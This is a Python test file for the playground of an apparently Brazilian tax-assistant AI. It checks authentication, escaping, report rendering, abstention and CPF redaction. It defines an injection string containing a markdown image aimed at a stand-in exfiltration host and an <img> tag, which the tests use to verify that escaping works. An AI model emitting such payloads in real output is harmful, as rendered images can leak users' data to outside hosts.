import asyncio
import base64
from collections.abc import AsyncIterator, Iterator
from pathlib import Path
from typing import Any

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from pydantic import SecretStr

from irpf_ai.agents.contract import (
    AgentEvent,
    AnswerResult,
    CacheInfo,
    Citation,
    ClaimOut,
    DoneEvent,
    ErrorEvent,
    QueryRun,
    StatusEvent,
    Tabela,
    VerificationStep,
)
from irpf_ai.agents.stub import StubAnswerAgent
from irpf_ai.api.app import create_app
from irpf_ai.core.config import Settings
from irpf_ai.playground import render
from irpf_ai.playground.app import responder

USUARIO, SENHA = "cesar", "senha-de-teste-do-playground"
INJECAO = "![x](http://exfiltra.example/?d=1) [link](http://x) <img src=x> `codigo`"


def _auth(usuario: str = USUARIO, senha: str = SENHA) -> dict[str, str]:
    token = base64.b64encode(f"{usuario}:{senha}".encode()).decode()
    return {"Authorization": f"Basic {token}"}


@pytest.fixture
def com_playground(settings: Settings) -> Settings:
    return settings.model_copy(
        update={"playground_user": USUARIO, "playground_password": SecretStr(SENHA)}
    )


@pytest.fixture
def client(com_playground: Settings) -> Iterator[TestClient]:
    with TestClient(create_app(com_playground, answer_agent=StubAnswerAgent())) as c:
        yield c


def test_playground_exige_basic_auth_so_no_proprio_prefixo(client: TestClient) -> None:
    assert client.get("/playground/").status_code == 401
    assert client.get("/playground/", headers=_auth(senha="errada")).status_code == 401
    assert client.get("/playground/", headers={"Authorization": "Basic !!!"}).status_code == 401
    sem = client.get("/playground/")
    assert sem.headers["www-authenticate"].startswith("Basic")
    assert client.get("/playground/", headers=_auth()).status_code == 200
    assert client.get("/health").status_code == 200  # o resto da API não pede senha


def test_playground_desligado_sem_usuario_e_senha(settings: Settings) -> None:
    with TestClient(create_app(settings, answer_agent=StubAnswerAgent())) as c:
        assert c.get("/playground/", headers=_auth()).status_code == 404


def _result(**extra: Any) -> AnswerResult:
    base: dict[str, Any] = {
        "answer": "x",
        "claims": [ClaimOut(texto=f"Fato com {INJECAO}", citacoes=["Consulta:1", "TipoItem:TI-A"],
                            natureza="fato_grafo", origem="codigo", confianca=0.9,
                            sinalizacoes=["proposto"])],
        "citations": [
            Citation(ref="Consulta:1", label="Consulta", props={"ferramenta": "t"}),
            Citation(ref="TipoItem:TI-A", label="TipoItem", status="proposto",
                     props={"nome": INJECAO}),
        ],
        "tables": [Tabela(titulo="T", colunas=["A"], linhas=[[INJECAO]],
                          citacoes_por_linha=[["Consulta:1"]])],
        "queries": [QueryRun(ref="Consulta:1", rota="ferramenta", ferramenta="ranking_complexidade",
                             cypher="MATCH (n) RETURN n", linhas=1, latency_ms=12.0,
                             derivacao="critérios versão 2026-12-21.2")],
        "verification": [VerificationStep(camada=1, regra="citacao_existe", ok=True)],
        "confidence": 0.9,
        "route": ["ferramenta"],
        "latency_ms": {"total": 120.0},
        "versao_carga": "contribuinte=v1",
        "agent_version": "respostas-0.1",
    }  # fmt: skip
    return AnswerResult(**(base | extra))


def test_dados_do_grafo_saem_escapados_sem_link_imagem_ou_html() -> None:
    r = _result()
    for texto in (render.resposta(r), render.citacoes(r), render.relatorio("p", r)):
        assert "![x](" not in texto
        assert "[link](" not in texto
        assert "<img" not in texto
    assert "_(proposto)_" in render.resposta(r)


def test_citacao_de_varias_linhas_mantem_as_quebras_e_sai_escapada() -> None:
    texto = f"Manual:\n“Podem:\n- livro {INJECAO}”"
    claim = ClaimOut(texto=texto, citacoes=["Consulta:1"], natureza="orientacao_receita",
                     origem="codigo")  # fmt: skip
    resposta = render.resposta(_result(claims=[claim]))
    abstencao = render.resposta(_result(answer=texto, claims=[claim], tables=[], abstained=True,
                                        abstention_reason="fonte_nao_aprovada"))  # fmt: skip
    assert resposta.startswith("- Manual:  \n  “Podem:  \n  \\- livro ")
    assert "\n\nManual:  \n  “Podem:  \n  \\- livro " in abstencao
    for texto_na_tela in (resposta, abstencao):
        assert "![x](" not in texto_na_tela
        assert "<img" not in texto_na_tela
        assert "&lt;img" in texto_na_tela


def test_relatorio_tem_pergunta_resposta_criterio_e_evidencias() -> None:
    texto = render.relatorio("Quais os 5 mais complexos?", _result())

    for secao in ("## Pergunta", "## Resposta", "## Critério e derivação", "## Verificação",
                  "## Citações", "## Consultas"):  # fmt: skip
        assert secao in texto
    assert "critérios versão 2026\\-12\\-21.2" in texto or "critérios versão 2026-12-21.2" in texto
    assert "MATCH (n) RETURN n" in texto


def test_abstencao_mostra_o_motivo() -> None:
    r = _result(claims=[], tables=[], citations=[], queries=[], abstained=True,
                abstention_reason="sem_contexto", confidence=0.0)  # fmt: skip
    assert "Não sei / precisa revisão humana" in render.resposta(r)
    assert "sem contexto" in render.verificacao(r)


def test_o_painel_diz_de_onde_veio_a_explicacao_reaproveitada() -> None:
    acerto = _result(cache=CacheInfo(hit=True, origin_request_id="r9"))
    assert "**Cache:** explicação da requisição r9" in render.verificacao(acerto)
    assert "**Cache:**" not in render.verificacao(_result())


class ChatFalso:
    def __init__(self, eventos: list[AgentEvent]) -> None:
        self.eventos = eventos
        self.perguntas: list[str] = []

    async def stream(
        self, question: str, *, conversation_id: str, request_id: str
    ) -> AsyncIterator[AgentEvent]:
        self.perguntas.append(question)
        for e in self.eventos:
            yield e


def _app(chat: ChatFalso) -> FastAPI:
    app = FastAPI()
    app.state.chat = chat
    return app


async def test_turno_passa_pelo_chat_service_e_preenche_os_paineis() -> None:
    chat = ChatFalso([StatusEvent(stage="roteando"), DoneEvent(result=_result())])

    saidas = [s async for s in responder(_app(chat), "Pergunta?", [], "")]

    assert chat.perguntas == ["Pergunta?"]  # o ChatService (pseudonimização, prazo) é quem roda
    andamento, final = saidas[0], saidas[-1]
    assert andamento[0][-1]["content"] == "_Entendendo a pergunta…_"
    historico, verificacao, citacoes, consultas, relatorio, conversa = final
    assert historico[-1]["role"] == "assistant"
    assert "**Confiança:** 0.90" in verificacao
    assert "TipoItem:TI-A" in citacoes
    assert "ranking\\_complexidade" in consultas
    conteudo = await asyncio.to_thread(Path(relatorio).read_text, encoding="utf-8")
    assert conteudo.startswith("# Relatório")
    assert conversa  # id de conversa criado na primeira pergunta


async def test_erro_publico_vira_aviso_sem_travar() -> None:
    erro = ErrorEvent(code="llm_indisponivel", message="Serviço de IA indisponível no momento.")
    saidas = [s async for s in responder(_app(ChatFalso([erro])), "p", [], "c1")]

    historico = saidas[-1][0]
    assert "Serviço indisponível no momento" in historico[-1]["content"]
    assert saidas[-1][-1] == "c1"


async def test_pergunta_vazia_nao_chama_o_chat() -> None:
    chat = ChatFalso([])
    saidas = [s async for s in responder(_app(chat), "   ", [], "")]
    assert chat.perguntas == []
    assert len(saidas) == 1


CPF_SINTETICO = "123.456.789-09"  # DV válido, número obviamente fictício


def _sem_cpf(valor: object) -> bool:
    texto = repr(valor)
    return CPF_SINTETICO not in texto and "12345678909" not in texto


@pytest.mark.parametrize("abstencao", [False, True])
async def test_cpf_da_pergunta_so_chega_ao_chat_service(abstencao: bool) -> None:
    extra: dict[str, Any] = (
        {"claims": [], "tables": [], "citations": [], "queries": [], "abstained": True,
         "abstention_reason": "entrada_com_pii", "confidence": 0.0}
        if abstencao else {}
    )  # fmt: skip
    chat = ChatFalso([StatusEvent(stage="roteando"), DoneEvent(result=_result(**extra))])
    pergunta = f"documentos do {CPF_SINTETICO}"

    saidas = [s async for s in responder(_app(chat), pergunta, [], "")]

    assert chat.perguntas == [pergunta]  # o ChatService pseudonimiza; ele recebe o original
    assert all(_sem_cpf(s[0]) for s in saidas)  # histórico em todos os eventos
    relatorio = saidas[-1][4]
    conteudo = await asyncio.to_thread(Path(relatorio).read_text, encoding="utf-8")
    assert _sem_cpf(conteudo)
    assert "<cpf>" in conteudo.replace("&lt;", "<").replace("&gt;", ">")


def test_url_de_arquivo_da_fila_leva_o_prefixo_atras_de_proxy(client: TestClient) -> None:
    from gradio import route_utils
    from starlette.requests import Request

    montagem = next(r for r in client.app.routes if getattr(r, "path", "") == "/playground")  # type: ignore[attr-defined]
    raiz = montagem.app.root_path  # o que a fila usa para montar a URL do arquivo
    assert raiz == "/playground"

    # Atrás do proxy do Railway chega X-Forwarded-Host: a raiz precisa manter o prefixo.
    pedido = Request({"type": "http", "method": "POST", "scheme": "http", "path":
                      "/playground/gradio_api/queue/join", "query_string": b"", "root_path": "",
                      "server": ("api", 8000), "headers": [(b"x-forwarded-host", b"api.exemplo"),
                                                         (b"x-forwarded-proto", b"https")]})  # fmt: skip
    url = route_utils.get_root_url(request=pedido, route_path="/gradio_api/queue/join",
                                   root_path=raiz)  # fmt: skip
    assert url == "https://api.exemplo/playground"
